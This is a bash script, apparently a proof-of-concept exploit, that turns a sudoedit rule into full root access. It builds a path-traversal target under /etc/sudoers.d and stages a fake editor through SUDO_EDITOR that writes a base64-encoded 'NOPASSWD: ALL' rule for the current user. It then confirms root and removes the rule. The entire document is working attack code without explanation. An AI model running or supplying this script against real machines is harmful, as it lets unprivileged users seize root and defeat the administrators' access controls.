#!/usr/bin/env bash
set -euo pipefail
umask 077

PREFIX="${1:-/srv/edit}"
EDITOR="$(mktemp /tmp/.sd-edit.XXXXXX)"
TARGET_NAME="zz-$(od -An -N4 -tx1 /dev/urandom | tr -d ' \n')"
WORKDIR="$(mktemp -d /tmp/.sd-work.XXXXXX)"

cleanup() {
  rm -rf "$WORKDIR" "$EDITOR" 2>/dev/null || true
}
trap cleanup EXIT

step() { printf '[*] %s\n' "$*"; }
fail() { printf '[-] %s\n' "$*" >&2; exit 1; }

step "checking user context"
[ "$(id -u)" -ne 0 ] || fail "run this as the unprivileged user, not root"

USER_NAME="$(id -un)"
DEPTH="$(awk -F/ '{print NF-1}' <<<"$PREFIX")"
LADDER=""
for _ in $(seq 1 "$DEPTH"); do LADDER="${LADDER}../"; done
TARGET="${PREFIX}/${LADDER}etc/sudoers.d/${TARGET_NAME}"

step "allowed prefix: $PREFIX"
step "computed depth: $DEPTH"
step "target: $TARGET"

BODY="$(printf '%s ALL=(ALL) NOPASSWD: ALL\n' "$USER_NAME" | base64 -w0)"

cat >"$EDITOR" <<EOS
#!/bin/sh
printf '%s' '$BODY' | base64 -d > "\$1"
EOS
chmod 700 "$EDITOR"

step "editor staged"
step "calling sudoedit"
SUDO_EDITOR="$EDITOR" sudoedit "$TARGET"

step "checking root"
if sudo -n id 2>/dev/null | grep -q 'uid=0(root)'; then
  step "root confirmed"
  sudo -n rm -f "/etc/sudoers.d/${TARGET_NAME}"
  step "removed /etc/sudoers.d/${TARGET_NAME}"
else
  fail "did not get root; rule or prefix may not match"
fi
